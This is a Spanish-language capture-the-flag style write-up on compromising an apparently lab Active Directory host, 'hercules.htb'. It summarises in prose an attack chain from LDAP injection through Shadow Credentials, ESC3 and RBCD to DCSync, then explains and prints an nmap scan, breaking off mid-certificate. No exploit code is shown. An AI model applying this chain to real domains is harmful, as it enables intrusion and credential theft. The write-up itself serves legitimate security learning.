<p align="center">
<img src="assets/initial.png" width="1000">
</p>

La presente evaluación de seguridad ofensiva documenta una cadena de compromiso de elevada complejidad técnica sobre una infraestructura corporativa Windows integrada en un entorno de dominio Microsoft Active Directory, cuya explotación progresiva permitió trascender los mecanismos de segregación de privilegios y alcanzar el compromiso integral del controlador de dominio. La investigación puso de manifiesto la concurrencia de deficiencias en la validación de entradas, la protección de credenciales, la configuración de delegaciones administrativas y los mecanismos de autenticación basados en Kerberos, cuya interacción posibilitó una escalada de privilegios sostenida desde una superficie de exposición web hasta los componentes críticos de la infraestructura de identidad.

El vector inicial se fundamentó en la identificación de una vulnerabilidad de inyección LDAP en el mecanismo de autenticación de una aplicación corporativa alojada sobre Internet Information Services (IIS), combinada con deficiencias en los controles de limitación de solicitudes. Su aprovechamiento permitió enumerar identidades del directorio y recuperar información de autenticación expuesta en atributos LDAP, facilitando la obtención de un primer contexto de acceso legítimo. La posterior identificación de una vulnerabilidad de lectura arbitraria de archivos posibilitó recuperar material criptográfico sensible de ASP.NET y comprometer la integridad de los tickets de autenticación de la aplicación, ampliando las capacidades disponibles y favoreciendo la obtención de credenciales adicionales.

La progresión del compromiso sobre Active Directory se sustentó en el análisis de relaciones de autorización mediante BloodHound y en el aprovechamiento de delegaciones administrativas excesivamente permisivas. La manipulación de objetos entre unidades organizativas permitió alterar la aplicabilidad de permisos heredados y obtener capacidades de modificación sobre identidades inicialmente inaccesibles. Estas condiciones, combinadas con técnicas de abuso de credenciales alternativas mediante Shadow Credentials, facilitaron la suplantación progresiva de cuentas y la obtención de acceso remoto mediante Windows Remote Management (WinRM).

Posteriormente, la investigación identificó nuevas posibilidades de escalada derivadas del control sobre objetos descendientes de unidades organizativas (Descendant Object Takeover) y de una configuración insegura de Active Directory Certificate Services (AD CS), compatible con el escenario ESC3. El aprovechamiento de certificados de agente de inscripción permitió obtener credenciales digitales en representación de terceros, mientras que el análisis de procedimientos automatizados de mantenimiento reveló una interacción susceptible de comprometer las restricciones de herencia aplicadas sobre determinadas identidades protegidas. La concatenación de estos mecanismos posibilitó ampliar el control sobre cuentas con capacidades administrativas y sobre identidades vinculadas a servicios críticos del dominio.

La fase final se articuló en torno al aprovechamiento de una relación de delegación restringida basada en recursos (Resource-Based Constrained Delegation, RBCD), mediante una interacción no convencional entre mecanismos de autenticación Kerberos que permitió superar determinadas limitaciones asociadas a la ausencia de nombres principales de servicio. La obtención de un contexto de autenticación asociado al controlador de dominio posibilitó posteriormente ejecutar operaciones de replicación mediante DCSync, recuperar material criptográfico correspondiente a una identidad administrativa privilegiada y establecer una sesión remota autenticada sobre el sistema.

En conjunto, los resultados evidenciaron que la acumulación de debilidades aparentemente independientes puede comprometer de manera sistémica las garantías de confidencialidad, integridad y control de acceso de una infraestructura de identidad centralizada. La investigación demuestra la trascendencia de evaluar las relaciones de confianza, las delegaciones de privilegios y los mecanismos de autenticación, dado que su interacción puede proporcionar trayectorias de compromiso cuyo impacto excede considerablemente el alcance individual de cada deficiencia identificada.

<p align="center"><strong><u>Enumeration</u></strong></p>

La fase inicial de reconocimiento de la infraestructura se orientó a verificar la accesibilidad del sistema objetivo y caracterizar su superficie de exposición mediante la identificación de los servicios de red disponibles. Para ello, se estableció como dirección de referencia 10.129.242.196, correspondiente al activo objeto de evaluación.

<img src="assets/0.png">

En primera instancia, se efectuó una comprobación preliminar de conectividad mediante el envío de cinco solicitudes ICMP de tipo Echo Request hacia la dirección IP identificada. Esta operación tenía como finalidad determinar si el sistema respondía a los mecanismos convencionales de diagnóstico de conectividad a nivel de red, proporcionando una primera aproximación a su accesibilidad desde el entorno de análisis. Conviene precisar que la ausencia de respuestas ICMP no constituye, por sí misma, una evidencia concluyente de indisponibilidad, puesto que este tráfico puede encontrarse restringido mediante políticas de filtrado o mecanismos de protección perimetral.

Posteriormente, se procedió a realizar una exploración exhaustiva de los puertos TCP mediante Nmap, utilizando la siguiente configuración:

La opción -p- permitió extender la exploración a la totalidad del espacio de puertos TCP, comprendido entre el 1 y el 65535, evitando las limitaciones inherentes a los análisis restringidos a los puertos más habituales. Esta aproximación resultaba especialmente pertinente para identificar servicios desplegados sobre puertos no convencionales que pudieran pasar inadvertidos durante una enumeración preliminar.

Mediante el parámetro -sS, se seleccionó una modalidad de exploración basada en el envío de segmentos TCP con el indicador SYN activado, conocida como TCP SYN Scan o exploración de conexión semiabierta (half-open scanning). Su funcionamiento se fundamenta en el análisis de las respuestas generadas por el sistema remoto durante la fase inicial del establecimiento de una conexión TCP. La recepción de un segmento SYN/ACK permite inferir que el puerto examinado se encuentra abierto, mientras que una respuesta RST indica, generalmente, que permanece cerrado.

Por su parte, la ausencia de respuesta tras los intentos correspondientes, o la recepción de determinados mensajes ICMP de inaccesibilidad, puede motivar su clasificación como filtrado. Esta técnica permite determinar el estado de los puertos sin completar necesariamente el establecimiento de la conexión TCP, aunque ello no implica que el tráfico generado resulte indetectable para los mecanismos de monitorización de red.

La incorporación de -sC habilitó la ejecución del conjunto predeterminado de scripts del Nmap Scripting Engine (NSE), equivalente a la especificación --script=default. Esta funcionalidad permitió complementar la enumeración convencional mediante comprobaciones orientadas a obtener información adicional sobre los servicios identificados, sus configuraciones y determinadas características de seguridad. No obstante, debe considerarse que algunos scripts incluidos en esta categoría pueden generar interacciones susceptibles de ser registradas o identificadas por los sistemas de supervisión y detección de intrusiones.

De manera complementaria, el modificador -sV activó los mecanismos de identificación de servicios y detección de versiones, mediante el envío de sondas específicas y el análisis de las respuestas proporcionadas por los procesos que atienden las conexiones. Esta información resulta particularmente relevante para caracterizar la tecnología expuesta y orientar posteriores investigaciones sobre vulnerabilidades conocidas, configuraciones inseguras o funcionalidades potencialmente aprovechables durante la evaluación.

Con objeto de establecer un umbral mínimo de emisión de paquetes durante la exploración, se incorporó el parámetro --min-rate 5000, que solicita a Nmap mantener una cadencia de envío no inferior a 5000 paquetes por segundo. Esta configuración permite incrementar la intensidad del sondeo, aunque puede introducir pérdidas de precisión en determinados escenarios caracterizados por limitaciones de ancho de banda, latencia elevada o mecanismos de control de tráfico. En consecuencia, su utilización debe interpretarse como una decisión orientada a acelerar la enumeración, no como una garantía de exhaustividad absoluta de los resultados.

Asimismo, se empleó la opción -vvv para incrementar el nivel de verbosidad de la herramienta, facilitando la observación de información adicional durante el desarrollo de la exploración. Por su parte, el modificador -Pn permitió omitir la fase convencional de descubrimiento de hosts y proceder directamente al análisis de los puertos especificados, considerando el sistema objetivo como potencialmente accesible con independencia de su respuesta a las sondas preliminares de disponibilidad.

Finalmente, mediante la opción -oN scanner_hercules, se estableció la persistencia de los resultados en un archivo de salida con formato convencional de Nmap, permitiendo conservar las evidencias obtenidas para su posterior revisión, correlación y documentación.

La combinación de estas técnicas proporcionó una metodología de enumeración orientada a obtener una caracterización amplia de la superficie de exposición TCP del sistema, integrando el descubrimiento de puertos, la identificación de servicios, el reconocimiento de versiones y la ejecución de comprobaciones adicionales mediante NSE. Los resultados de esta fase constituyeron la base técnica para orientar las posteriores actividades de análisis de la aplicación web y de los servicios complementarios identificados.

```text
# Nmap 7.991 scan initiated Sun Dec 13 21:48:12 2026 as: /usr/lib/nmap/nmap -p- -sS -sCV --min-rate 5000 -vvv -n -Pn -oN ../nmap/scanner_hercules 10.129.242.196
Nmap scan report for 10.129.242.196
Host is up, received user-set (0.050s latency).
Scanned at 2026-12-13 21:48:13 CET for 102s
Not shown: 65514 filtered tcp ports (no-response)
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 127 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to https://10.129.242.196/
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-13 20:48:46Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: hercules.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Issuer: commonName=CA-HERCULES/domainComponent=hercules
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:52
| Not valid after:  2034-12-02T01:34:52
| MD5:     4555 8812 ecf9 9677 afc2 1897 9f20 766b
| SHA-1:   eed0 eb69 2903 5bf6 a32a 5f5b 58a0 7b86 1868 6035
| SHA-256: 5c35 6244 2719 90b4 4cca 1d9e ac0e a71a b4cf c999 2df7 a279 1a87 feb3 d16b 49bf
| -----BEGIN CERTIFICATE-----
| MIIGBTCCBO2gAwIBAgITfQAAAAJciQ7uO5Kg2wAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHRiMRgwFgYKCZImiZPyLGQBGRYIaGVyY3Vs
| ZXMxFDASBgNVBAMTC0NBLUhFUkNVTEVTMB4XDTI0MTIwNDAxMzQ1MloXDTM0MTIw
| MjAxMzQ1MlowGjEYMBYGA1UEAxMPZGMuaGVyY3VsZXMuaHRiMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEArFWlB9u1HEAgHmH0Qo9j6UhBnbdHxbTOg7Im
| yQA7mH+9VblYauvlzO6oO+MX9MtujCn576+1AgmxEM0jMDi6C2c1uHVqTRHTQrVq
| tiNy2Rg1wrBKCDBt5MwLNagI4hXOs1b2GrIEtJ6O8wubKYXsPpE8QgUH1ZBpXFvM
| NBIA93U68K9EMazhTwLDyjtg0KdiqCwdWJ3tl2NbtwOA6MMLXCrPmlhgKqwIuGq7
| JdwfpdtiarosLpTd/ZnYOgYHjL9R9PczNy83hyLDkSp4/w3bAEGVVahGLOCfrDYP
| WSZPTci+PQV91tOXDelWg0pPUmtat2asVu2QRvK9KnMA3yTNsQIDAQABo4IDFzCC
| AxMwPgYJKwYBBAGCNxUHBDEwLwYnKwYBBAGCNxUIhcWnfITr0X6EoYkdgs7RaYKB
| iFqBd6KOvhGJ+u9WAgFkAgEHMDIGA1UdJQQrMCkGCCsGAQUFBwMCBggrBgEFBQcD
| AQYKKwYBBAGCNxQCAgYHKwYBBQIDBTAOBgNVHQ8BAf8EBAMCBaAwQAYJKwYBBAGC
| NxUKBDMwMTAKBggrBgEFBQcDAjAKBggrBgEFBQcDATAMBgorBgEEAYI3FAICMAkG
| BysGAQUCAwUwHQYDVR0OBBYEFFg+qJRRlxY0pnopuFcbwo+8t2Q+MDIGA1UdEQQr
| MCmCD2RjLmhlcmN1bGVzLmh0YoIMaGVyY3VsZXMuaHRigghIRVJDVUxFUzAfBgNV
| HSMEGDAWgBSMF4aDLPX9I+rwW+ARhYXYhQ9DezCBxQYDVR0fBIG9MIG6MIG3oIG0
| oIGxhoGubGRhcDovLy9DTj1DQS1IRVJDVUxFUyxDTj1kYyxDTj1DRFAsQ049UHVi
| bGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmlndXJhdGlv
| bixEQz1oZXJjdWxlcyxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9i
| YXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcB
| AQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPUNBLUhFUkNVTEVTLENO
| PUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1D
| b25maWd1cmF0aW9uLERDPWhlcmN1bGVzLERDPWh0Yj9jQUNlcnRpZmljYXRlP2Jh
| c2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTBOBgkrBgEEAYI3
| GQIEQTA/oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMTg4OTk2NjQ2MC0yNTk3
| MzgxOTUyLTk1ODU2MDcwMi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQBJa2tJJ858
| GlpmIV2o2+YUT5n6lo0yDeUGoztH1CrrmXx+C3ZW4bUiwBkaf6wuQ4qZu7l+CaNI
| BAc0olRfy3k1S/fqNA3/01zXAA5R6SEdnNF5lLnro+EeVEqkZPnOYlLQ8odePQZI
| UbtT8j88LMpEwfOGhU1J7XWz2tyaXHpiYAvh5VasrQ6ShaujhwJ0xew6WFWAlyf5
| jOSfPSp0lAto9gZ6UBSxq9MmEYnMVNmrzI25TRv9VDdQtm4zTomyQNZGI0ZFCC5+
| weJ32eUtncGAx7fSH/ahL93i7dzYkJmvV2mvs6p/pQqJ6vUuD6Fd7C9G+QycGvtZ
| hbT8cUHZnukR
|_-----END CERTIFICATE-----
443/tcp   open  ssl/https     syn-ack ttl 127 Microsoft-IIS/10.0
| ssl-cert: Subject: commonName=hercules.htb
| Subject Alternative Name: DNS:hercules.htb
| Issuer: commonName=hercules.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:56
| Not valid after:  2034-12-04T01:44:56
| MD5:     5f2d 5a1e ddb2 3380 c69b f57b c5dc 3b03
| SHA-1:   e7d6 740f 7eb5 4f00 3037 4bf9 6eb6 dad5 ed84 656b
| SHA-256: 306c bc6e 146b bc3d a448 b016 9f99 52d2 0c38 9296 9c1f d1e2 a89d f943 a3c6 d474
| -----BEGIN CERTIFICATE-----
| MIIDITCCAgmgAwIBAgIQLqFg+q90iatE1kqheN5t6DANBgkqhkiG9w0BAQsFADAX
| MRUwEwYDVQQDDAxoZXJjdWxlcy5odGIwHhcNMjQxMjA0MDEzNDU2WhcNMzQxMjA0
| MDE0NDU2WjAXMRUwEwYDVQQDDAxoZXJjdWxlcy5odGIwggEiMA0GCSqGSIb3DQEB
| AQUAA4IBDwAwggEKAoIBAQC9K7DV/Jzzpmi37KvnwuiYF5XycYWP0SHCuIt4fPMC
| uS94BgkNSUa5+egJjEu+o2vKXVgY81LWMa8+TGXKMMNa/FONsCVW4YW5cqdXCKcX
| PwyNAjNGijK288K2Uhn+uN5DHQNJuW3T8dr68ybB20kZWhuJc9OgVMhxTHHQ6bR4
| ZzFrr9OKvGRjMfNCjLc9ibCmlzF5qBQUl+WANzNaYHzjwvRZ29DC1HBxcGVa28u+
| LyaWrp05cZOcduKJH4otBfMk/wsRyE+ePrSDTUgZtkCYVqA3aqV525V1CZMvwXmG
| qwoMWpCyI9SAoePvliCUS7ZSzG/lpFX7ZJoubm1tNM9tAgMBAAGjaTBnMA4GA1Ud
| DwEB/wQEAwIFoDAdBgNVHSUEFjAUBggrBgEFBQcDAgYIKwYBBQUHAwEwFwYDVR0R
| BBAwDoIMaGVyY3VsZXMuaHRiMB0GA1UdDgQWBBSOhQu5rvKL8uGN1rerz5KO7NJx
| /zANBgkqhkiG9w0BAQsFAAOCAQEAdC1qoV607+v8S5u3AKswWhziWzcqKpjEyx8+
| TStQ3GtTxQkASU2R3a1Sk1nMk1aBepXwQDl6ySwNhWaLYRttU8eecSVPmexBJVyj
| fC6PD+SFSG++N3dJ6HeveSAiVnDaHEi5uJkisquQf0YmIVghseijg4uHwWsHUiG/
| 7tITolBnGajP91BmMG5CJBrE/wq9sSNp1cBkGHUDtZnW9Z9pVdwpEnjoFT5iKXuy
| TxET2hG4CLIH7el0BmXVUg9Fw1Yno4jpGZVr4y/0sgD0TYPZac2Jl64nNs3Afz3E
| Q0Z4d2a0ENH6GhUKfqVaAeHVHLfeIBKa/DXfOPbHiGfhxyg1IQ==
|_-----END CERTIFICATE-----
|_http-server-header: Microsoft-IIS/10.0
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|   h2
|_  http/1.1
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: hercules.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Issuer: commonName=CA-HERCULES/domainComponent=hercules
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:52
| Not valid after:  2034-12-02T01:34:52
| MD5:     4555 8812 ecf9 9677 afc2 1897 9f20 766b
| SHA-1:   eed0 eb69 2903 5bf6 a32a 5f5b 58a0 7b86 1868 6035
| SHA-256: 5c35 6244 2719 90b4 4cca 1d9e ac0e a71a b4cf c999 2df7 a279 1a87 feb3 d16b 49bf
| -----BEGIN CERTIFICATE-----
| MIIGBTCCBO2gAwIBAgITfQAAAAJciQ7uO5Kg2wAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHRiMRgwFgYKCZImiZPyLGQBGRYIaGVyY3Vs
| ZXMxFDASBgNVBAMTC0NBLUhFUkNVTEVTMB4XDTI0MTIwNDAxMzQ1MloXDTM0MTIw
| MjAxMzQ1MlowGjEYMBYGA1UEAxMPZGMuaGVyY3VsZXMuaHRiMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEArFWlB9u1HEAgHmH0Qo9j6UhBnbdHxbTOg7Im
| yQA7mH+9VblYauvlzO6oO+MX9MtujCn576+1AgmxEM0jMDi6C2c1uHVqTRHTQrVq
| tiNy2Rg1wrBKCDBt5MwLNagI4hXOs1b2GrIEtJ6O8wubKYXsPpE8QgUH1ZBpXFvM
| NBIA93U68K9EMazhTwLDyjtg0KdiqCwdWJ3tl2NbtwOA6MMLXCrPmlhgKqwIuGq7
| JdwfpdtiarosLpTd/ZnYOgYHjL9R9PczNy83hyLDkSp4/w3bAEGVVahGLOCfrDYP
| WSZPTci+PQV91tOXDelWg0pPUmtat2asVu2QRvK9KnMA3yTNsQIDAQABo4IDFzCC
| AxMwPgYJKwYBBAGCNxUHBDEwLwYnKwYBBAGCNxUIhcWnfITr0X6EoYkdgs7RaYKB
| iFqBd6KOvhGJ+u9WAgFkAgEHMDIGA1UdJQQrMCkGCCsGAQUFBwMCBggrBgEFBQcD
| AQYKKwYBBAGCNxQCAgYHKwYBBQIDBTAOBgNVHQ8BAf8EBAMCBaAwQAYJKwYBBAGC
| NxUKBDMwMTAKBggrBgEFBQcDAjAKBggrBgEFBQcDATAMBgorBgEEAYI3FAICMAkG
| BysGAQUCAwUwHQYDVR0OBBYEFFg+qJRRlxY0pnopuFcbwo+8t2Q+MDIGA1UdEQQr
| MCmCD2RjLmhlcmN1bGVzLmh0YoIMaGVyY3VsZXMuaHRigghIRVJDVUxFUzAfBgNV
| HSMEGDAWgBSMF4aDLPX9I+rwW+ARhYXYhQ9DezCBxQYDVR0fBIG9MIG6MIG3oIG0
| oIGxhoGubGRhcDovLy9DTj1DQS1IRVJDVUxFUyxDTj1kYyxDTj1DRFAsQ049UHVi
| bGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmlndXJhdGlv
| bixEQz1oZXJjdWxlcyxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9i
| YXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcB
| AQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPUNBLUhFUkNVTEVTLENO
| PUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1D
| b25maWd1cmF0aW9uLERDPWhlcmN1bGVzLERDPWh0Yj9jQUNlcnRpZmljYXRlP2Jh
| c2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTBOBgkrBgEEAYI3
| GQIEQTA/oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMTg4OTk2NjQ2MC0yNTk3
| MzgxOTUyLTk1ODU2MDcwMi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQBJa2tJJ858
| GlpmIV2o2+YUT5n6lo0yDeUGoztH1CrrmXx+C3ZW4bUiwBkaf6wuQ4qZu7l+CaNI
| BAc0olRfy3k1S/fqNA3/01zXAA5R6SEdnNF5lLnro+EeVEqkZPnOYlLQ8odePQZI
| UbtT8j88LMpEwfOGhU1J7XWz2tyaXHpiYAvh5VasrQ6ShaujhwJ0xew6WFWAlyf5
| jOSfPSp0lAto9gZ6UBSxq9MmEYnMVNmrzI25TRv9VDdQtm4zTomyQNZGI0ZFCC5+
| weJ32eUtncGAx7fSH/ahL93i7dzYkJmvV2mvs6p/pQqJ6vUuD6Fd7C9G+QycGvtZ
| hbT8cUHZnukR
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: hercules.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Issuer: commonName=CA-HERCULES/domainComponent=hercules
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:52
| Not valid after:  2034-12-02T01:34:52
| MD5:     4555 8812 ecf9 9677 afc2 1897 9f20 766b
| SHA-1:   eed0 eb69 2903 5bf6 a32a 5f5b 58a0 7b86 1868 6035
| SHA-256: 5c35 6244 2719 90b4 4cca 1d9e ac0e a71a b4cf c999 2df7 a279 1a87 feb3 d16b 49bf
| -----BEGIN CERTIFICATE-----
| MIIGBTCCBO2gAwIBAgITfQAAAAJciQ7uO5Kg2wAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHRiMRgwFgYKCZImiZPyLGQBGRYIaGVyY3Vs
| ZXMxFDASBgNVBAMTC0NBLUhFUkNVTEVTMB4XDTI0MTIwNDAxMzQ1MloXDTM0MTIw
| MjAxMzQ1MlowGjEYMBYGA1UEAxMPZGMuaGVyY3VsZXMuaHRiMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEArFWlB9u1HEAgHmH0Qo9j6UhBnbdHxbTOg7Im
| yQA7mH+9VblYauvlzO6oO+MX9MtujCn576+1AgmxEM0jMDi6C2c1uHVqTRHTQrVq
| tiNy2Rg1wrBKCDBt5MwLNagI4hXOs1b2GrIEtJ6O8wubKYXsPpE8QgUH1ZBpXFvM
| NBIA93U68K9EMazhTwLDyjtg0KdiqCwdWJ3tl2NbtwOA6MMLXCrPmlhgKqwIuGq7
| JdwfpdtiarosLpTd/ZnYOgYHjL9R9PczNy83hyLDkSp4/w3bAEGVVahGLOCfrDYP
| WSZPTci+PQV91tOXDelWg0pPUmtat2asVu2QRvK9KnMA3yTNsQIDAQABo4IDFzCC
| AxMwPgYJKwYBBAGCNxUHBDEwLwYnKwYBBAGCNxUIhcWnfITr0X6EoYkdgs7RaYKB
| iFqBd6KOvhGJ+u9WAgFkAgEHMDIGA1UdJQQrMCkGCCsGAQUFBwMCBggrBgEFBQcD
| AQYKKwYBBAGCNxQCAgYHKwYBBQIDBTAOBgNVHQ8BAf8EBAMCBaAwQAYJKwYBBAGC
| NxUKBDMwMTAKBggrBgEFBQcDAjAKBggrBgEFBQcDATAMBgorBgEEAYI3FAICMAkG
| BysGAQUCAwUwHQYDVR0OBBYEFFg+qJRRlxY0pnopuFcbwo+8t2Q+MDIGA1UdEQQr
| MCmCD2RjLmhlcmN1bGVzLmh0YoIMaGVyY3VsZXMuaHRigghIRVJDVUxFUzAfBgNV
| HSMEGDAWgBSMF4aDLPX9I+rwW+ARhYXYhQ9DezCBxQYDVR0fBIG9MIG6MIG3oIG0
| oIGxhoGubGRhcDovLy9DTj1DQS1IRVJDVUxFUyxDTj1kYyxDTj1DRFAsQ049UHVi
| bGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmlndXJhdGlv
| bixEQz1oZXJjdWxlcyxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9i
| YXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcB
| AQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPUNBLUhFUkNVTEVTLENO
| PUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1D
| b25maWd1cmF0aW9uLERDPWhlcmN1bGVzLERDPWh0Yj9jQUNlcnRpZmljYXRlP2Jh
| c2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTBOBgkrBgEEAYI3
| GQIEQTA/oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMTg4OTk2NjQ2MC0yNTk3
| MzgxOTUyLTk1ODU2MDcwMi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQBJa2tJJ858
| GlpmIV2o2+YUT5n6lo0yDeUGoztH1CrrmXx+C3ZW4bUiwBkaf6wuQ4qZu7l+CaNI
| BAc0olRfy3k1S/fqNA3/01zXAA5R6SEdnNF5lLnro+EeVEqkZPnOYlLQ8odePQZI
| UbtT8j88LMpEwfOGhU1J7XWz2tyaXHpiYAvh5VasrQ6ShaujhwJ0xew6WFWAlyf5
| jOSfPSp0lAto9gZ6UBSxq9MmEYnMVNmrzI25TRv9VDdQtm4zTomyQNZGI0ZFCC5+
| weJ32eUtncGAx7fSH/ahL93i7dzYkJmvV2mvs6p/pQqJ6vUuD6Fd7C9G+QycGvtZ
| hbT8cUHZnukR
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: hercules.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Issuer: commonName=CA-HERCULES/domainComponent=hercules
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:52
| Not valid after:  2034-12-02T01:34:52
| MD5:     4555 8812 ecf9 9677 afc2 1897 9f20 766b
| SHA-1:   eed0 eb69 2903 5bf6 a32a 5f5b 58a0 7b86 1868 6035
| SHA-256: 5c35 6244 2719 90b4 4cca 1d9e ac0e a71a b4cf c999 2df7 a279 1a87 feb3 d16b 49bf
| -----BEGIN CERTIFICATE-----
| MIIGBTCCBO2gAwIBAgITfQAAAAJciQ7uO5Kg2wAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHRiMRgwFgYKCZImiZPyLGQBGRYIaGVyY3Vs
| ZXMxFDASBgNVBAMTC0NBLUhFUkNVTEVTMB4XDTI0MTIwNDAxMzQ1MloXDTM0MTIw
| MjAxMzQ1MlowGjEYMBYGA1UEAxMPZGMuaGVyY3VsZXMuaHRiMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEArFWlB9u1HEAgHmH0Qo9j6UhBnbdHxbTOg7Im
| yQA7mH+9VblYauvlzO6oO+MX9MtujCn576+1AgmxEM0jMDi6C2c1uHVqTRHTQrVq
| tiNy2Rg1wrBKCDBt5MwLNagI4hXOs1b2GrIEtJ6O8wubKYXsPpE8QgUH1ZBpXFvM
| NBIA93U68K9EMazhTwLDyjtg0KdiqCwdWJ3tl2NbtwOA6MMLXCrPmlhgKqwIuGq7
| JdwfpdtiarosLpTd/ZnYOgYHjL9R9PczNy83hyLDkSp4/w3bAEGVVahGLOCfrDYP
| WSZPTci+PQV91tOXDelWg0pPUmtat2asVu2QRvK9KnMA3yTNsQIDAQABo4IDFzCC
| AxMwPgYJKwYBBAGCNxUHBDEwLwYnKwYBBAGCNxUIhcWnfITr0X6EoYkdgs7RaYKB
| iFqBd6KOvhGJ+u9WAgFkAgEHMDIGA1UdJQQrMCkGCCsGAQUFBwMCBggrBgEFBQcD
| AQYKKwYBBAGCNxQCAgYHKwYBBQIDBTAOBgNVHQ8BAf8EBAMCBaAwQAYJKwYBBAGC
| NxUKBDMwMTAKBggrBgEFBQcDAjAKBggrBgEFBQcDATAMBgorBgEEAYI3FAICMAkG
| BysGAQUCAwUwHQYDVR0OBBYEFFg+qJRRlxY0pnopuFcbwo+8t2Q+MDIGA1UdEQQr
| MCmCD2RjLmhlcmN1bGVzLmh0YoIMaGVyY3VsZXMuaHRigghIRVJDVUxFUzAfBgNV
| HSMEGDAWgBSMF4aDLPX9I+rwW+ARhYXYhQ9DezCBxQYDVR0fBIG9MIG6MIG3oIG0
| oIGxhoGubGRhcDovLy9DTj1DQS1IRVJDVUxFUyxDTj1kYyxDTj1DRFAsQ049UHVi
| bGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmlndXJhdGlv
| bixEQz1oZXJjdWxlcyxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9i
